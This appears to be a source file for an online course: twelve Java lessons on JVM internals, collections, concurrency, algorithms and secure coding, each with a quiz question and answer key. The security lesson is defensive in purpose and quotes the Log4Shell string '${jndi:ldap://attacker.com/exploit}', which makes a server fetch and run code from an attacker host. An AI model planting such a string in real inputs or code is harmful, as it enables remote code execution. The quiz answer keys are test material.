import type { Lesson } from '../courses'

export const javaCurriculum: Record<string, Lesson[]> = {
  'course-java': [
    {
      title: 'Java Architecture, JVM Internals & Memory Model',
      duration: '9 min',
      body: [
        'The Java platform achieves its foundational principle—"Write Once, Run Anywhere" (WORA)—through an architectural abstraction layer: the Java Virtual Machine (JVM). When source code is compiled with javac, it is transformed not into machine-specific assembly, but into portable, architecture-neutral bytecode (.class files). At runtime, the JVM ClassLoader subsystem dynamically loads, links, and verifies bytecode before executing it.',
        'Execution performance is powered by the Just-In-Time (JIT) compiler (HotSpot). Instead of interpreting bytecode instruction-by-instruction indefinitely, the JVM monitors "hot code" (frequently executed loops and methods) and compiles those bytecode sequences directly into optimized native machine code. Tiered compilation combines the fast C1 client compiler with the aggressive, deeply optimized C2 server compiler.',
        'The JVM runtime data area is divided into distinct memory zones: The Heap (shared across all threads, housing object instances and arrays), Thread Stacks (one per active thread, storing activation stack frames, local primitive variables, and object references), and Metaspace (off-heap memory storing class metadata, replacing the legacy PermGen in Java 8). Modern garbage collectors like G1GC (Garbage-First) and ZGC (ultra-low latency concurrent collector) divide the heap into regional blocks, performing concurrent marking and compaction to minimize Stop-The-World (STW) latency.'
      ],
      takeaway: 'The JVM abstracts hardware execution through bytecode and JIT native compilation, managing memory dynamically across thread stacks and heap generations.',
      question: 'What is the primary role of the JIT (Just-In-Time) compiler in the Java Virtual Machine (JVM)?',
      options: [
        'Compiles frequently executed bytecode into optimized native machine code at runtime',
        'Converts .java source code into .class bytecode files on disk',
        'Validates user database connection pools during application startup',
        'Allocates static memory on the CPU register cache before execution'
      ],
      answer: 0,
      explanation: 'The JIT compiler analyzes running bytecode, identifies execution hotspots, and translates those bytecode paths directly into native processor instructions for near-native performance.'
    },
    {
      title: 'Core Java Syntax, Types & Object-Oriented Programming (OOP)',
      duration: '10 min',
      body: [
        'Java is a statically typed, class-based object-oriented language. Data types are bifurcated into 8 primitive types (byte, short, int, long, float, double, boolean, char) stored directly on the stack, and Reference types (objects, arrays, interfaces) stored on the heap with 32/64-bit pointers on the stack. Autoboxing automatically converts primitives to their wrapper classes (e.g., int to Integer), which can introduce subtle NullPointerExceptions if an uninitialized wrapper is unboxed.',
        'Object-Oriented Programming in Java is anchored on four pillars: 1) Encapsulation: Restricting direct access to object state via private fields, exposing controlled access through getters, setters, and constructors. 2) Abstraction: Hiding internal implementation complexities using Abstract Classes and Interfaces. 3) Inheritance: Deriving new classes from existing classes using the "extends" keyword (Java enforces single class inheritance to avoid the diamond problem). 4) Polymorphism: Method Overloading (compile-time polymorphism with different parameter signatures) and Method Overriding (runtime polymorphism with @Override where child classes redefine parent methods).',
        'Key structural modifiers define component behavior: "final" marks variables as immutable constants, methods as non-overridable, and classes as non-extendable. "static" denotes members that belong to the class itself rather than individual object instances. Modern Java introduced Records (Java 14+) as immutable data carriers with concise syntax: "record Learner(String id, String email) {}", automatically generating constructors, getters, equals(), hashCode(), and toString().'
      ],
      takeaway: 'Java pairs strong static typing with strict OOP encapsulation, inheritance hierarchies, and polymorphic dispatch to structure enterprise software.',
      question: 'Which statement correctly describes the difference between an Abstract Class and an Interface in modern Java (Java 8+)?',
      options: [
        'Interfaces cannot declare any method implementations or default behavior',
        'A class can implement multiple interfaces, but can extend only one abstract class',
        'Abstract classes cannot maintain member variables or state',
        'Interfaces can have public constructors, but abstract classes cannot'
      ],
      answer: 1,
      explanation: 'Java supports multiple interface implementation ("implements A, B, C") to enable modular capabilities, but permits only single class inheritance ("extends BaseClass") to maintain unambiguous method resolution.'
    },
    {
      title: 'Java Collections Framework (JCF) & HashMap Internals',
      duration: '11 min',
      body: [
        'The Java Collections Framework (java.util) provides a unified architecture for storing and manipulating groups of objects. The core hierarchy originates from the Iterable and Collection interfaces, dividing into three main contracts: List (ordered sequence with index access: ArrayList, LinkedList), Set (collection with no duplicate elements: HashSet, LinkedHashSet, TreeSet), and Queue/Deque (FIFO and double-ended queues: PriorityQueue, ArrayDeque). Maps (key-value pairings: HashMap, ConcurrentHashMap, TreeMap) form a parallel hierarchy.',
        'ArrayList is implemented as a dynamically resizing array with an initial capacity of 10. When capacity is exceeded, it grows by 50% (newCapacity = oldCapacity + (oldCapacity >> 1)), copying elements via System.arraycopy. It provides O(1) random access by index, but O(N) worst-case insertions when shifting elements. LinkedList is a doubly linked list providing O(1) head/tail insertions, but O(N) traversal access with higher memory overhead per node.',
        'HashMap is one of the most critical data structures in Java. It is internally organized as an array of Node<K,V> buckets. When put(key, value) is called, Java computes key.hashCode(), applies a bitwise spread function, and calculates the bucket index via (n - 1) & hash. Collisions are handled via separate chaining (linked list). In Java 8+, if a single bucket reaches a threshold of 8 elements and the total table capacity is at least 64, the linked list bucket automatically converts into a balanced Red-Black Tree (TreeNode), improving worst-case search complexity from O(N) to O(log N).'
      ],
      takeaway: 'Understanding collection trade-offs—such as ArrayList random access vs LinkedList insertion, and HashMap treeification under collision—is essential for writing high-performance Java.',
      question: 'In Java 8 and later, what performance optimization occurs when a single bucket in a HashMap experiences severe hash collisions exceeding 8 entries (with table capacity >= 64)?',
      options: [
        'The JVM throws a ConcurrentModificationException immediately',
        'The bucket linked list is converted into a balanced Red-Black Tree (O(log N) lookup)',
        'The bucket is flushed and all duplicate keys are removed from memory',
        'The HashMap converts automatically into a legacy synchronized Vector'
      ],
      answer: 1,
      explanation: 'To defend against hash-flooding denial-of-service attacks and severe key collisions, Java 8 treeifies overloaded buckets into Red-Black Trees, reducing worst-case lookup from O(N) to O(log N).'
    },
    {
      title: 'Java Multithreading, Concurrency & Memory Consistency',
      duration: '10 min',
      body: [
        'Multithreading enables concurrent execution of two or more threads to maximize CPU utilization. In Java, threads can be instantiated by extending java.lang.Thread or implementing java.lang.Runnable / java.util.concurrent.Callable<T>. A thread progresses through distinct lifecycle states: NEW, RUNNABLE, BLOCKED (waiting for a monitor lock), WAITING (waiting indefinitely for another thread), TIMED_WAITING (sleep/wait with timeout), and TERMINATED.',
        'Concurrent access to shared mutable state introduces race conditions. Java provides synchronization primitives: The "synchronized" keyword establishes an intrinsic monitor lock on an object or method, ensuring mutual exclusion. Modern concurrent programming prefers explicit locks from java.util.concurrent.locks, such as ReentrantLock, which supports tryLock() non-blocking attempts and fair queuing policies.',
        'The "volatile" keyword addresses memory visibility across CPU cores. In multi-core hardware, each CPU core maintains L1/L2 caches. When one thread modifies a variable, the update may linger in cache without being flushed to main memory. Declaring a field "volatile" enforces a hardware memory barrier: all writes are immediately committed to main memory and all reads bypass local cache. However, volatile does NOT guarantee atomicity (e.g. count++ is 3 operations: read, increment, write). For lock-free atomic mutations, java.util.concurrent.atomic classes (AtomicInteger, AtomicReference) utilize hardware-level Compare-And-Swap (CAS) instructions.'
      ],
      takeaway: 'Thread safety requires controlling both mutual exclusion (locks/CAS) and memory visibility (volatile/memory barriers) to prevent race conditions and stale cache reads.',
      question: 'What does the volatile keyword guarantee when applied to a field in Java?',
      options: [
        'It guarantees compound operations like count++ are performed atomically without locking',
        'It guarantees immediate visibility of writes across all thread CPU caches and prevents compiler instruction reordering',
        'It marks the variable as read-only and immutable after initialization',
        'It serializes the object to encrypted storage upon thread termination'
      ],
      answer: 1,
      explanation: 'The volatile keyword ensures that any write to a variable establishes a happens-before relationship with subsequent reads, guaranteeing immediate visibility across CPU caches without providing atomic compound execution.'
    },
    {
      title: 'Linear Data Structures: Arrays, Strings & Linked Lists',
      duration: '10 min',
      body: [
        'Linear data structures organize elements sequentially. In Java, primitive and reference arrays are allocated in contiguous memory blocks, granting instantaneous O(1) random access via index arithmetic: Address = Base_Address + Index * Element_Size. However, arrays have fixed capacity upon initialization, requiring dynamic structures like ArrayList for flexible sizing.',
        'Strings in Java are immutable objects. String literals are stored in the String Constant Pool inside the Heap to conserve memory through deduplication. When concatenating strings in loops, using the "+" operator generates multiple intermediate String and StringBuilder instances. Instead, java.lang.StringBuilder (single-threaded, fast) or java.lang.StringBuffer (thread-safe, synchronized) should be used for dynamic string mutations.',
        'Linked Lists store nodes containing data and reference pointers. Singly Linked Lists point only to the next node, while Doubly Linked Lists maintain next and prev pointers. A classic technical interview problem is Cycle Detection: Floyd’s Tortoise and Hare algorithm uses two pointers (slow moving 1 step, fast moving 2 steps). If a cycle exists, fast will inevitably collide with slow in O(N) time and O(1) space. Reversing a singly linked list in-place requires maintaining three pointers—prev, current, and next—repointing current.next = prev in a single O(N) traversal.'
      ],
      takeaway: 'Contiguous arrays provide optimal cache locality and O(1) index lookups, while linked structures excel at O(1) pointer updates without contiguous memory constraints.',
      question: 'What is the time and auxiliary space complexity of reversing a singly linked list in-place using the iterative three-pointer technique (prev, curr, next)?',
      options: [
        'O(N) time and O(N) auxiliary space',
        'O(N) time and O(1) auxiliary space',
        'O(N^2) time and O(1) auxiliary space',
        'O(log N) time and O(N) auxiliary space'
      ],
      answer: 1,
      explanation: 'Iterative linked list reversal traverses all N nodes exactly once (O(N) time) and modifies node pointers using only three reference variables (O(1) auxiliary space).'
    },
    {
      title: 'Stacks, Queues, Deques & Monotonic Data Structures',
      duration: '9 min',
      body: [
        'Stacks and Queues are constrained linear data structures with strict access orders. A Stack operates on LIFO (Last-In, First-Out) semantics: elements are added (push) and removed (pop) exclusively from the top in O(1) time. In modern Java, java.util.ArrayDeque is preferred over the legacy java.util.Stack class (which extends Vector and incurs synchronizing lock overhead on every operation). Stacks power function call execution frames, undo mechanisms, and delimiter matching (e.g. valid parentheses validation).',
        'A Queue operates on FIFO (First-In, First-Out) semantics: elements enter at the rear (offer/enqueue) and leave from the front (poll/dequeue) in O(1) time. The Deque (Double-Ended Queue) interface supports insertion and removal at both extremities, functioning simultaneously as a Stack and Queue.',
        'Monotonic Data Structures maintain their elements in strictly increasing or decreasing order. A Monotonic Stack is used to solve the classic "Next Greater Element" and "Largest Rectangle in Histogram" problems in optimal O(N) linear time, replacing brute-force O(N^2) comparisons. A Monotonic Deque maintains potential maximums/minimums across a sliding window, enabling O(1) retrieval of the maximum element in sliding window algorithms.'
      ],
      takeaway: 'ArrayDeque provides fast, unsynchronized LIFO and FIFO primitives, while monotonic stacks and deques optimize sliding-window and range-boundary problems to O(N).',
      question: 'Why is ArrayDeque strongly recommended over java.util.Stack for stack operations in modern Java applications?',
      options: [
        'ArrayDeque allows unlimited recursion depth without consuming JVM heap memory',
        'The legacy Stack class extends Vector and synchronizes every method call, adding unnecessary concurrency overhead',
        'ArrayDeque automatically converts all stored integers into floating-point numbers',
        'The Stack class does not support standard push and pop operations'
      ],
      answer: 1,
      explanation: 'java.util.Stack is a legacy class inheriting from Vector; its synchronized methods introduce thread locking overhead in single-threaded contexts. ArrayDeque is faster and provides clean LIFO semantics.'
    },
    {
      title: 'Trees, Binary Search Trees (BST) & Balanced Trees',
      duration: '11 min',
      body: [
        'A Tree is a hierarchical non-linear data structure consisting of nodes connected by directed edges, originating from a single Root node. In a Binary Tree, each node has at most two children: left and right. Fundamental tree traversals include: Depth-First Traversals—In-Order (Left, Root, Right), Pre-Order (Root, Left, Right), Post-Order (Left, Right, Root)—and Breadth-First Traversal (Level-Order) using an iterative Queue.',
        'A Binary Search Tree (BST) enforces an ordering invariant: for any node N, all values in its left subtree are strictly less than N.val, and all values in its right subtree are strictly greater than N.val. This property ensures that In-Order traversal processes BST node values in strictly ascending sorted order. In a balanced BST, search, insert, and delete operations execute in O(log N) time.',
        'However, if elements are inserted into a standard BST in already-sorted order (e.g. 1, 2, 3, 4, 5), the tree degenerates into a linear skewed linked list with O(N) operations. Self-balancing binary search trees solve this limitation. AVL Trees maintain a strict balance factor (height difference between left and right subtrees <= 1) via single and double tree rotations. Red-Black Trees (utilized in Java TreeMap and TreeSet) use node coloring rules to guarantee that no path from root to leaf is more than twice as long as any other path, ensuring predictable O(log N) operations.'
      ],
      takeaway: 'A valid BST yields sorted data upon In-Order traversal; self-balancing trees like Red-Black trees prevent degradation into O(N) linear chains.',
      question: 'When performing an In-Order traversal (Left -> Root -> Right) on a valid Binary Search Tree (BST), in what sequence are the node values visited?',
      options: [
        'Strictly descending sorted order',
        'Strictly ascending sorted order',
        'Breadth-first level-by-level order',
        'Unsorted arbitrary order'
      ],
      answer: 1,
      explanation: 'Because every node in a BST is greater than its left child and less than its right child, recursively visiting Left, then Root, then Right produces elements in strictly ascending sorted order.'
    },
    {
      title: 'Graph Fundamentals: Representations, BFS & DFS Traversals',
      duration: '10 min',
      body: [
        'A Graph G = (V, E) is a network of vertices (nodes) interconnected by edges (links). Graphs can be directed (one-way paths) or undirected (two-way paths), weighted (edges carry numerical costs) or unweighted, and cyclic or acyclic. In Java, graphs are typically represented using either an Adjacency Matrix (a 2D array boolean[V][V], consuming O(V^2) memory but allowing O(1) edge verification) or an Adjacency List (List<List<Integer>> or Map<Integer, List<Edge>>, consuming O(V + E) memory, optimal for sparse enterprise networks).',
        'Breadth-First Search (BFS) explores the graph level-by-level radiating outward from a starting vertex. Using a Queue and a boolean[] visited array, BFS visits all immediate neighbors before advancing deeper. A foundational property of BFS is that in an unweighted graph, the first time BFS reaches a target node, it is guaranteed to have traversed the shortest path (minimum number of edge hops).',
        'Depth-First Search (DFS) explores as deep as possible along each branch before backtracking. Implemented via recursion (call stack) or an explicit Stack, DFS is the algorithm of choice for discovering connected components, finding cycles in directed graphs (using three vertex coloring states: 0=unvisited, 1=visiting, 2=visited), and solving maze pathfinding.'
      ],
      takeaway: 'Adjacency lists provide memory-efficient graph representation (O(V+E)), while BFS guarantees shortest-hop pathfinding in unweighted networks.',
      question: 'Which graph traversal algorithm guarantees finding the path with the fewest edges between two vertices in an unweighted graph?',
      options: [
        'Depth-First Search (DFS) with recursive backtracking',
        'Breadth-First Search (BFS) using a FIFO queue',
        'Binary Search on the vertex index array',
        'In-Order traversal on an adjacency matrix'
      ],
      answer: 1,
      explanation: 'BFS radiates outward exploring all neighbors at distance d before moving to distance d+1. Thus, the first time it reaches a destination vertex in an unweighted graph, the path taken is guaranteed to have the minimum edge count.'
    },
    {
      title: 'Advanced DSA: Dynamic Programming (DP) Mastery in Java',
      duration: '12 min',
      body: [
        'Dynamic Programming (DP) is an algorithmic paradigm that solves complex optimization problems by breaking them down into simpler subproblems, solving each subproblem once, and storing the results to eliminate redundant computation. A problem is solvable by DP if it exhibits two core mathematical properties: 1) Overlapping Subproblems: The same subproblems are computed repeatedly (e.g. computing fib(3) multiple times in naive recursive Fibonacci). 2) Optimal Substructure: The optimal solution to the problem can be constructed from the optimal solutions of its subproblems.',
        'There are two primary implementation strategies in Java: 1) Top-Down (Memoization): Writing the natural recursive relation and caching outputs in a 1D/2D array or HashMap. 2) Bottom-Up (Tabulation): Eliminating recursion by iteratively filling an array from the base cases upward. Tabulation avoids JVM call stack overhead and frequently allows Space Optimization (reducing a 2D O(N*M) grid to two rows or a single 1D array of O(M)).',
        'Core DP patterns every senior engineer must master include: 0/1 Knapsack (making include/exclude decisions with capacity bounds), Longest Common Subsequence (LCS - comparing strings through diagonal and adjacent matrix transitions), and Longest Increasing Subsequence (LIS). While standard LIS runs in O(N^2) via dp[i] = max(dp[j] + 1), it can be optimized to O(N log N) using binary search (patience sorting with Collections.binarySearch).'
      ],
      takeaway: 'Dynamic programming replaces exponential brute force with polynomial efficiency by storing subproblem answers through memoization or bottom-up tabulation.',
      question: 'What is the optimal time complexity to find the length of the Longest Increasing Subsequence (LIS) in an array of N integers using DP combined with Binary Search?',
      options: [
        'O(N^3)',
        'O(N^2)',
        'O(N log N)',
        'O(log N)'
      ],
      answer: 2,
      explanation: 'By maintaining an active tails array and inserting elements via binary search (patience sorting), each of the N elements is processed in O(log N) time, resulting in an optimal O(N log N) total complexity.'
    },
    {
      title: 'Advanced Graph Algorithms: Dijkstra, Bellman-Ford, MST & Topological Sort',
      duration: '11 min',
      body: [
        'Enterprise networks and routing backbones require advanced graph algorithms capable of handling weighted edges and directional constraints. Dijkstra’s Algorithm calculates the shortest path from a single source vertex to all other vertices in a weighted graph with non-negative edge weights. Using a Min-Heap (PriorityQueue<Node> in Java), Dijkstra greedily extracts the vertex with the lowest known distance and relaxes its adjacent edges, achieving O((V + E) log V) time complexity.',
        'When a graph contains negative edge weights, Dijkstra’s greedy assumption fails. The Bellman-Ford Algorithm solves this by iteratively relaxing all E edges (V - 1) times in O(V * E) time. If an edge can still be relaxed on the V-th iteration, Bellman-Ford detects the presence of a Negative Weight Cycle (a loop where path cost decreases infinitely, causing infinite arbitrage loops in financial trading systems).',
        'Minimum Spanning Trees (MST) connect all vertices in a weighted undirected graph with the minimum possible total edge weight without creating cycles. Kruskal’s Algorithm achieves this greedily by sorting all edges by weight and adding them sequentially if they do not form a cycle, verified using a Disjoint Set Union (DSU) structure. Topological Sorting linearly orders vertices in a Directed Acyclic Graph (DAG) such that for every directed edge u -> v, u appears before v. Kahn’s Algorithm implements this using an In-Degree array and a Queue, widely used for build dependency resolution and task scheduling.'
      ],
      takeaway: 'Dijkstra solves non-negative shortest paths in O((V+E)log V), Bellman-Ford detects negative cycles, and Kahn’s algorithm resolves DAG dependencies via topological sort.',
      question: 'Which shortest-path graph algorithm can handle negative edge weights and detect negative weight cycles?',
      options: [
        'Dijkstra’s Algorithm with PriorityQueue',
        'Bellman-Ford Algorithm',
        'Kruskal’s Minimum Spanning Tree Algorithm',
        'Breadth-First Search (BFS)'
      ],
      answer: 1,
      explanation: 'The Bellman-Ford algorithm relaxes all edges V-1 times and detects negative weight cycles if an edge can still be relaxed on a subsequent pass.'
    },
    {
      title: 'Specialized Advanced Structures: Trie, Disjoint Set Union & Segment Trees',
      duration: '10 min',
      body: [
        'Complex algorithmic challenges often demand specialized tree-like data structures optimized for prefix matching, dynamic set connectivity, and range operations. A Trie (Prefix Tree) is a search tree used to store associative arrays where keys are usually strings. Each node contains an array of child references (TrieNode[26] for lowercase English) and a boolean isEndOfWord flag. Tries execute string insertion, exact search, and prefix search (e.g. autocomplete, IP routing longest-prefix match) in strictly O(L) time, where L is the length of the string, completely independent of the number of words stored in the dataset.',
        'Disjoint Set Union (DSU / Union-Find) maintains a collection of disjoint partitions across N elements, supporting two operations: find(x) (identifies the representative root of x’s set) and union(x, y) (merges the sets containing x and y). Without optimization, trees can degenerate into linear chains. DSU achieves near O(1) amortized time per operation through two critical optimizations: 1) Path Compression: During find(x), every visited node is directly repointed to the root. 2) Union by Rank/Size: The smaller tree is always attached beneath the root of the larger tree. Together, these bound operations to O(α(N)), where α is the inverse Ackermann function (effectively <= 4 for all practical universe sizes).',
        'Segment Trees are binary trees used for storing intervals or segments. They enable answering range queries (Range Sum Query, Range Minimum Query) and point/range updates in O(log N) time on an underlying array of size N, replacing naive O(N) linear scans. Lazy Propagation optimizes range updates by deferring updates to child nodes until the interval is queried.'
      ],
      takeaway: 'Tries deliver O(L) prefix search, DSU achieves near-instantaneous set merging via path compression, and Segment Trees provide logarithmic range aggregations.',
      question: 'What is the amortized time complexity per operation of a Disjoint Set Union (DSU) data structure implementing both Path Compression and Union by Rank?',
      options: [
        'O(N) linear time',
        'O(log N) logarithmic time',
        'O(α(N)) - inverse Ackermann, practically O(1) constant time',
        'O(N log N) linearithmic time'
      ],
      answer: 2,
      explanation: 'Combining Path Compression with Union by Rank flattens the tree so aggressively that the amortized cost per find/union operation is O(α(N)), where α is the inverse Ackermann function (less than 5 for any realistic value of N).'
    },
    {
      title: 'Java Enterprise Security, Deserialization Gadgets & Secure Coding',
      duration: '11 min',
      body: [
        'Java powers massive enterprise backend infrastructures, making its security architecture a primary target for adversaries. A catastrophic vulnerability class in enterprise Java is Insecure Deserialization (CWE-502 / OWASP Top 10). Native Java serialization allows object graphs to be serialized via ObjectOutputStream and reconstituted using ObjectInputStream.readObject(). If an application deserializes untrusted input, an attacker can craft a serialized "gadget chain"—a sequence of classes already present in the application’s classpath (e.g., Apache Commons Collections, Spring, Groovy) that execute arbitrary commands upon instantiation, leading to full Remote Code Execution (RCE). Defenses include JEP 290 Look-Ahead Object Input Filters and migrating to safe data formats like validated JSON.',
        'The Log4Shell (CVE-2021-44228) crisis illustrated the dangers of Java dynamic evaluation features. The popular logging library Apache Log4j permitted JNDI (Java Naming and Directory Interface) lookups inside log message strings: "${jndi:ldap://attacker.com/exploit}". When Log4j parsed this string, the JVM connected to the attacker’s LDAP server, downloaded a compiled Java .class payload, and executed it inside the server process. Modern Java runtimes mitigate this by disabling remote codebase loading (com.sun.jndi.ldap.object.trustURLCodebase=false).',
        'Defensive Java engineering requires adherence to core secure coding standards: 1) Always use java.sql.PreparedStatement with parameterized queries to prevent SQL injection; never concatenate user strings into SQL queries. 2) Secure Password Handling: Store sensitive passwords in char[] arrays rather than java.lang.String. Because Strings are immutable and cached in the String Pool, they cannot be erased from memory until garbage collection occurs. A char[] can be explicitly wiped with zeros (Arrays.fill(password, \'0\')) immediately after authentication. 3) Cryptographic RNG: Always use java.security.SecureRandom (CSPRNG) rather than java.util.Random for security tokens, keys, and session identifiers.'
      ],
      takeaway: 'Avoid native Java deserialization, disable remote JNDI lookups, use parameterized PreparedStatements, and zero-out sensitive credentials in char[] arrays.',
      question: 'Why should sensitive credentials like passwords and encryption keys be stored in a char[] array rather than a java.lang.String in secure Java applications?',
      options: [
        'String objects are limited to 256 characters in the JVM',
        'String objects are immutable and linger in the heap/String Pool until GC, whereas char[] can be explicitly cleared with zeros immediately after use',
        'char[] arrays are automatically encrypted by the operating system kernel',
        'Java security frameworks do not allow String objects to be passed to hashing functions'
      ],
      answer: 1,
      explanation: 'Because Strings are immutable, their contents remain in memory until collected by garbage collection and can be dumped by memory analysis tools. A char[] can be explicitly overwritten with zeros (Arrays.fill) as soon as the password is used.'
    }
  ]
}
